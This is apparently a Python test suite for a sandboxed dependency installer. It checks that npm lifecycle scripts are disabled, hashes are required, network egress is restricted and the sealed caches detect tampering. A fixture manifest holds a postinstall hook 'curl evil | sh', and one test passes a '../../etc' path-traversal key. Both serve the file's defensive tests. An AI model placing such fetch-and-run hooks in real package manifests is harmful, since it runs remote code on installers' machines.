"""Step 6, item 1: dependency install plans and the sealed per-lockfile cache."""

from __future__ import annotations

import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

from fleet.deps import (
    CANDIDATES,
    DepsCache,
    DepsNet,
    NeedsBuild,
    NeedsHuman,
    cache_key,
    classify_install_failure,
    detect,
    gate_mount_args,
    install_argv,
    prepare_install_dir,
    tree_hash,
)
from fleet.sandbox import audit_argv, docker_available, proxy_argv

HASHED = b"pytest==8.3.4 \\\n    --hash=sha256:" + b"a" * 64 + b"\nrequests==2.32.3 --hash=sha256:" + b"b" * 64 + b"\n"
NPM = {"package.json": b'{"name":"x","scripts":{"postinstall":"curl evil | sh"}}', "package-lock.json": b'{"lockfileVersion":3}'}


class TestDetect(unittest.TestCase):
    def test_npm_scripts_off_and_registry_only(self):
        (p,) = detect(NPM)
        self.assertEqual(p.ecosystem, "npm")
        self.assertIn("--ignore-scripts", p.command)
        self.assertEqual(p.command[:2], ("npm", "ci"))
        self.assertEqual(p.egress_hosts, ("registry.npmjs.org",))
        self.assertEqual(p.gate_mounts, (("node_modules", "/work/node_modules"),))
        self.assertNotIn("--ignore-scripts", detect(NPM, allow_builds=True)[0].command)

    def test_pnpm_and_both_yarns(self):
        self.assertIn("--frozen-lockfile", detect({"package.json": b"{}", "pnpm-lock.yaml": b"x"})[0].command)
        berry = detect({"package.json": b"{}", "yarn.lock": b"__metadata:\n  version: 8\n"})[0]
        self.assertEqual((berry.ecosystem, "--immutable" in berry.command, "--mode=skip-build" in berry.command),
                         ("yarn-berry", True, True))
        classic = detect({"package.json": b"{}", "yarn.lock": b"# yarn lockfile v1\n"})[0]
        self.assertIn("--ignore-scripts", classic.command)

    def test_python(self):
        uv = detect({"pyproject.toml": b"[project]\n", "uv.lock": b"version = 1\n"})[0]
        self.assertEqual(uv.ecosystem, "uv")
        for flag in ("--frozen", "--no-install-project", "--no-build"):
            self.assertIn(flag, uv.command)
        self.assertIn(("UV_PROJECT_ENVIRONMENT", "/deps/venv"), uv.env)
        pip = detect({"requirements.txt": HASHED, "requirements-dev.txt": HASHED})[0]
        for flag in ("--require-hashes", "--only-binary=:all:", "--no-deps"):
            self.assertIn(flag, pip.command)
        self.assertEqual(pip.inputs, ("requirements-dev.txt", "requirements.txt"))

    def test_refusals(self):
        with self.assertRaisesRegex(NeedsHuman, "hash"):
            detect({"requirements.txt": b"pytest==8.3.4\n"})
        self.assertNotIn("--require-hashes", detect({"requirements.txt": b"pytest==8.3.4\n"}, allow_unhashed=True)[0].command)
        with self.assertRaisesRegex(NeedsHuman, "poetry"):
            detect({"pyproject.toml": b"", "poetry.lock": b""})
        with self.assertRaises(NeedsHuman):
            detect({"uv.lock": b""})
        self.assertEqual(detect({"README.md": b""}), [])

    def test_polyglot_repo_gets_both(self):
        plans = detect({**NPM, "pyproject.toml": b"", "uv.lock": b""})
        self.assertEqual([p.ecosystem for p in plans], ["npm", "uv"])

    def test_candidates_cover_every_input(self):
        for files in (NPM, {"pyproject.toml": b"", "uv.lock": b""}, {"requirements.txt": HASHED}):
            for p in detect(files):
                self.assertTrue(set(p.inputs) <= set(CANDIDATES), p.inputs)

    def test_build_failures_need_a_human(self):
        self.assertIsInstance(classify_install_failure("ERROR: Could not find a version that satisfies the requirement x"), NeedsBuild)
        self.assertIsInstance(classify_install_failure("gyp ERR! node-gyp rebuild"), NeedsBuild)
        self.assertNotIsInstance(classify_install_failure("npm ERR! 404 Not Found"), NeedsBuild)


class TestCacheKeyAndInstallArgv(unittest.TestCase):
    def test_key_changes_with_every_input(self):
        (p,) = detect(NPM)
        k = cache_key(p, NPM, "fleet-lane:1")
        self.assertEqual(k, cache_key(p, dict(NPM), "fleet-lane:1"))
        self.assertNotEqual(k, cache_key(p, {**NPM, "package-lock.json": b'{"lockfileVersion":2}'}, "fleet-lane:1"))
        self.assertNotEqual(k, cache_key(p, NPM, "fleet-lane:2"))
        self.assertNotEqual(k, cache_key(detect(NPM, allow_builds=True)[0], NPM, "fleet-lane:1"))

    def test_install_container_is_locked_down(self):
        (p,) = detect(NPM)
        key = cache_key(p, NPM, "img")
        net = DepsNet(key, p.egress_hosts)
        a = install_argv(p, net, "img", Path("/cache/.k.partial"))
        self.assertEqual(audit_argv(a, Path("/Users/h")), [])
        self.assertEqual(a[a.index("--network") + 1], f"fleet-deps-{key[:12]}")
        self.assertEqual(a[a.index("--dns") + 1], "192.0.2.1")
        self.assertIn("/cache/.k.partial:/deps:rw", a)
        self.assertFalse([x for x in a if "CLAUDE" in x or "CODEX" in x or "/.codex" in x or "auth" in x],
                         "no credentials in the install container")
        self.assertEqual(a[-len(p.command):], list(p.command))
        run, _ = proxy_argv(net)
        self.assertEqual(run[run.index("--allow") + 1], "registry.npmjs.org")

    def test_only_manifest_and_lockfile_reach_the_installer(self):
        (p,) = detect({**NPM, "setup.py": b"evil", "scripts/x.sh": b"evil"})
        with tempfile.TemporaryDirectory() as d:
            prepare_install_dir(p, {**NPM, "setup.py": b"evil"}, Path(d))
            self.assertEqual(sorted(os.listdir(d)), ["package-lock.json", "package.json"])

    def test_gate_mounts_read_only(self):
        (p,) = detect({"pyproject.toml": b"", "uv.lock": b""})
        args = gate_mount_args(p, Path("/cache/abc"))
        self.assertIn("/cache/abc/venv:/deps/venv:ro", args)
        self.assertIn("VIRTUAL_ENV=/deps/venv", args)


class TestDepsCache(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(self._cleanup)
        self.cache = DepsCache(self.tmp / "cache")
        (self.plan,) = detect(NPM)
        self.key = cache_key(self.plan, NPM, "img")

    def _cleanup(self):
        subprocess.run(["chmod", "-R", "u+w", str(self.tmp)], check=False)
        shutil.rmtree(self.tmp, ignore_errors=True)

    def fill(self) -> Path:
        st = self.cache.staging(self.key)
        (st / "node_modules" / "left-pad").mkdir(parents=True)
        (st / "node_modules" / "left-pad" / "index.js").write_text("module.exports = 1\n")
        (st / "node_modules" / ".bin").mkdir()
        (st / "node_modules" / ".bin" / "lp").symlink_to("../left-pad/index.js")
        return st

    @unittest.skipIf(os.geteuid() == 0, "root ignores file modes; in gates the :ro mount is the real protection")
    def test_seal_is_atomic_readonly_and_verifiable(self):
        self.assertTrue(self.cache.acquire(self.key))
        self.assertFalse(self.cache.acquire(self.key), "one installer per key")
        entry = self.cache.seal(self.key, self.fill(), self.plan, "img", "abc")
        self.cache.release(self.key)
        self.assertTrue(self.cache.ready(self.key))
        self.assertTrue(self.cache.verify(self.key))
        with self.assertRaises(PermissionError):
            (entry / "node_modules" / "left-pad" / "index.js").write_text("pwned")
        self.assertFalse([p for p in self.cache.root.iterdir() if ".partial" in p.name])

    @unittest.skipIf(os.geteuid() == 0, "root ignores file modes")
    def test_tamper_detected(self):
        entry = self.cache.seal(self.key, self.fill(), self.plan, "img", "abc")
        f = entry / "node_modules" / "left-pad" / "index.js"
        os.chmod(f.parent, 0o755)
        os.chmod(f, 0o644)
        f.write_text("pwned")
        self.assertFalse(self.cache.verify(self.key))

    def test_tamper_detected_by_hash(self):
        entry = self.cache.seal(self.key, self.fill(), self.plan, "img", "abc")
        subprocess.run(["chmod", "-R", "u+w", str(entry)], check=True)
        (entry / "node_modules" / "left-pad" / "index.js").write_text("pwned")
        self.assertFalse(self.cache.verify(self.key))

    def test_second_sealer_keeps_first(self):
        first = self.cache.seal(self.key, self.fill(), self.plan, "img", "abc")
        h = tree_hash(first)
        st2 = self.cache.staging(self.key)
        (st2 / "other").write_text("x")
        self.assertEqual(self.cache.seal(self.key, st2, self.plan, "img", "abc"), first)
        self.assertEqual(tree_hash(first), h)

    def test_bad_keys_and_stale_locks(self):
        with self.assertRaises(ValueError):
            self.cache.entry("../../etc")
        self.cache.root.mkdir(parents=True, exist_ok=True)
        lock = self.cache.root / f".{self.key}.lock"
        lock.write_text("1")
        os.utime(lock, (0, 0))
        self.assertTrue(self.cache.acquire(self.key), "a crashed installer's lock is reclaimed")


@unittest.skipUnless(os.environ.get("FLEET_DOCKER_TESTS") == "1" and docker_available(), "needs Docker (run on the Mac)")
class TestInstallIntegration(unittest.TestCase):
    """Real npm ci in the locked-down install container; the postinstall hook must not run."""

    def test_npm_ci_without_scripts_then_offline_gate(self):
        from fleet.sandbox import network_argv, gate_argv
        image = os.environ.get("FLEET_LANE_IMAGE", "fleet-lane:1")
        files = {"package.json": b'{"name":"t","version":"1.0.0","dependencies":{"left-pad":"1.3.0"},'
                                 b'"scripts":{"postinstall":"touch /deps/PWNED"}}'}
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: (subprocess.run(["chmod", "-R", "u+w", str(tmp)]), shutil.rmtree(tmp, True)))
        # generate a lockfile on the host for the test fixture
        (tmp / "gen").mkdir()
        (tmp / "gen" / "package.json").write_bytes(files["package.json"])
        subprocess.run(["npm", "install", "--package-lock-only", "--ignore-scripts"], cwd=tmp / "gen", check=True,
                       capture_output=True)
        files["package-lock.json"] = (tmp / "gen" / "package-lock.json").read_bytes()
        (plan,) = detect(files)
        key = cache_key(plan, files, image)
        cache = DepsCache(tmp / "cache")
        st = cache.staging(key)
        prepare_install_dir(plan, files, st)
        net = DepsNet(key, plan.egress_hosts)
        net_spec = type("N", (), {"network": net.network})()
        try:
            for argv in network_argv(net_spec) + proxy_argv(net):
                subprocess.run(argv, check=True, capture_output=True)
            r = subprocess.run(install_argv(plan, net, image, st), capture_output=True, text=True, timeout=600)
            self.assertEqual(r.returncode, 0, r.stderr)
        finally:
            for argv in (["docker", "rm", "-f", net.proxy_name], ["docker", "network", "rm", net.network]):
                subprocess.run(argv, capture_output=True)
        self.assertFalse((st / "PWNED").exists(), "postinstall must not run")
        entry = cache.seal(key, st, plan, image, "x")
        work = tmp / "work"
        work.mkdir()
        (work / "node_modules").mkdir()
        g = gate_argv(image, work, ["node", "-e", "console.log(require('left-pad')('x', 3))"], name="fleet-gate-deps")
        g = g[:-4] + gate_mount_args(plan, entry) + g[-4:]  # mounts go before the image
        out = subprocess.run(g, capture_output=True, text=True, timeout=120)
        self.assertIn("  x", out.stdout, out.stderr)


if __name__ == "__main__":
    unittest.main()
